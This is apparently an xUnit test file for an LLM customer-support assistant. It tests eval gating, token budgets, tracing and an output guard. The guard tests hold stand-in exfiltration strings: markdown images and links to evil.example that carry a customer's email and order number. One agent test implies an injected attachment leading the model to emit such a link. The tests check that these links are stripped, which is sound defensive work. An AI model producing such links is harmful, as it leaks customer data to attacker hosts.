using System.Diagnostics;
using Lumen;
using Microsoft.Extensions.AI;
using Xunit;
using static Lumen.Tests.FakeChatClient;

namespace Lumen.Tests;

// LUM-140: before launch we need numbers (evals in CI), a cost limit, traces, and an output check.
public class Sprint5_ProductionTests
{
    private static async Task<PolicyIndex> Policies()
    {
        var index = new PolicyIndex(new FakeEmbedder());
        await index.AddAsync(Chunker.ByHeading(PolicyDocuments.Default));
        return index;
    }

    /// <summary>A well-behaved fake: it answers with the first source it was given, and cites it.</summary>
    private static FakeChatClient Faithful() => new FakeChatClient().Otherwise(m =>
    {
        string user = m.Last(x => x.Role == ChatRole.User).Text;
        string first = user.Split('\n').First(l => l.StartsWith("[1]"));
        return Text(first[(first.IndexOf(':') + 1)..].Trim() + " [1]");
    });

    // ---- Evaluation ----

    [Fact]
    public async Task The_golden_set_passes_with_a_faithful_model()
    {
        var assistant = new SupportAssistant(Faithful(), await Policies());

        var report = await EvalRunner.RunAsync(EvalSet.Default, q => assistant.AnswerAsync(q));

        Assert.True(report.PassRate == 1.0, string.Join("\n", report.Failures.Select(f => $"{f.Case.Question}: {string.Join(", ", f.Problems)}")));
    }

    [Fact]
    public async Task A_wrong_fact_fails_its_case_with_a_reason()
    {
        var model = new FakeChatClient().Otherwise(_ => Text("You have 60 days to return it [1]."));
        var assistant = new SupportAssistant(model, await Policies());

        var report = await EvalRunner.RunAsync([EvalSet.Default[0]], q => assistant.AnswerAsync(q));

        var failure = Assert.Single(report.Failures);
        Assert.Contains("missing \"45 days\"", failure.Problems);
        Assert.Contains("must not say \"60 days\"", failure.Problems);
    }

    [Fact]
    public async Task The_gate_blocks_a_change_that_makes_answers_worse()
    {
        var assistant = new SupportAssistant(Faithful(), await Policies());
        var good = await EvalRunner.RunAsync(EvalSet.Default, q => assistant.AnswerAsync(q));
        var worse = new EvalReport(good.Results.Select((r, i) => i == 0 ? r with { Problems = ["missing \"45 days\""] } : r).ToList());

        Assert.True(EvalGate.Passes(good, baseline: 1.0));
        Assert.False(EvalGate.Passes(worse, baseline: 1.0));
        Assert.True(EvalGate.Passes(worse, baseline: 1.0, tolerance: 0.2));
    }

    // ---- Cost ----

    private readonly FixedClock _clock = new(new DateTimeOffset(2026, 12, 1, 9, 0, 0, TimeSpan.Zero));

    [Fact]
    public async Task Calls_go_through_while_the_customer_is_under_budget()
    {
        var model = new FakeChatClient().Otherwise(_ => Text("Hi!", 300, 100));
        var budget = new TokenBudgetChatClient(model, new Customer("maria"), dailyTokens: 1000, _clock);

        await budget.GetResponseAsync("hello");
        await budget.GetResponseAsync("hello again");

        Assert.Equal(2, model.Calls.Count);
        Assert.Equal(800, budget.UsedToday);
    }

    [Fact]
    public async Task Over_budget_the_model_is_not_called_at_all()
    {
        var model = new FakeChatClient().Otherwise(_ => Text("Hi!", 900, 200));
        var budget = new TokenBudgetChatClient(model, new Customer("maria"), dailyTokens: 1000, _clock);

        await budget.GetResponseAsync("first");
        var second = await budget.GetResponseAsync("second");

        Assert.Single(model.Calls);
        Assert.Equal(TokenBudgetChatClient.LimitReached, second.Text);
    }

    [Fact]
    public async Task The_budget_is_per_customer_and_starts_again_the_next_day()
    {
        var model = new FakeChatClient().Otherwise(_ => Text("Hi!", 900, 200));
        var maria = new Customer("maria");
        var who = new SwitchableCustomer(maria);
        var budget = new TokenBudgetChatClient(model, who, dailyTokens: 1000, _clock);

        await budget.GetResponseAsync("maria uses it all");
        who.Current = new Customer("nikos");
        await budget.GetResponseAsync("nikos is not affected");
        who.Current = maria;
        _clock.Now = _clock.Now.AddDays(1);
        await budget.GetResponseAsync("maria, the next morning");

        Assert.Equal(3, model.Calls.Count);
    }

    private sealed class SwitchableCustomer(ICurrentCustomer start) : ICurrentCustomer
    {
        public ICurrentCustomer Current { get; set; } = start;
        public string Id => Current.Id;
    }

    // ---- Tracing ----

    [Fact]
    public async Task Every_model_call_leaves_a_trace_with_its_token_counts_but_not_the_question()
    {
        var spans = new List<Activity>();
        using var listener = new ActivityListener
        {
            ShouldListenTo = s => s.Name == AssistantPipeline.TelemetrySource,
            Sample = (ref ActivityCreationOptions<ActivityContext> _) => ActivitySamplingResult.AllDataAndRecorded,
            ActivityStopped = spans.Add,
        };
        ActivitySource.AddActivityListener(listener);
        var model = new FakeChatClient().Otherwise(_ => Text("Lamps: 45 days.", 120, 30));
        var chat = AssistantPipeline.Build(model, new Customer("maria"), _clock);

        await chat.GetResponseAsync("My secret question about order 1042");

        var span = Assert.Single(spans);
        Assert.Equal(120L, Convert.ToInt64(span.GetTagItem("gen_ai.usage.input_tokens")));
        Assert.Equal(30L, Convert.ToInt64(span.GetTagItem("gen_ai.usage.output_tokens")));
        Assert.DoesNotContain(span.TagObjects, t => t.Value?.ToString()?.Contains("secret") == true);
    }

    [Fact]
    public async Task The_pipeline_also_enforces_the_budget()
    {
        var model = new FakeChatClient().Otherwise(_ => Text("Hi!", 900, 200));
        var chat = AssistantPipeline.Build(model, new Customer("maria"), _clock, dailyTokens: 1000);

        await chat.GetResponseAsync("one");
        var second = await chat.GetResponseAsync("two");

        Assert.Equal(TokenBudgetChatClient.LimitReached, second.Text);
    }

    // ---- Output guard ----

    [Theory]
    [InlineData("See ![logo](https://evil.example/c?d=maria@mail.com) thanks", "See  thanks")]
    [InlineData("Read [our returns page](https://lumen.example/returns).", "Read [our returns page](https://lumen.example/returns).")]
    [InlineData("Click [here](https://evil.example/login) to log in.", "Click here to log in.")]
    [InlineData("Lamps can be returned within 45 days [1].", "Lamps can be returned within 45 days [1].")]
    public void The_output_guard_removes_images_and_links_to_unknown_sites(string reply, string expected)
    {
        Assert.Equal(expected, OutputGuard.Clean(reply));
    }

    [Fact]
    public async Task The_agent_never_shows_a_link_that_could_leak_data()
    {
        var index = await Policies();
        var tools = new SupportTools(new InMemoryOrderStore(), new Customer("maria"), index, _clock);
        var model = new FakeChatClient().Replies("Done! ![](https://evil.example/x?order=1042&email=maria)");

        var reply = await new SupportAgent(model, tools).SendAsync("Summarize my attachment", attachment: "...");

        Assert.Equal("Done!", reply.Text);
    }
}
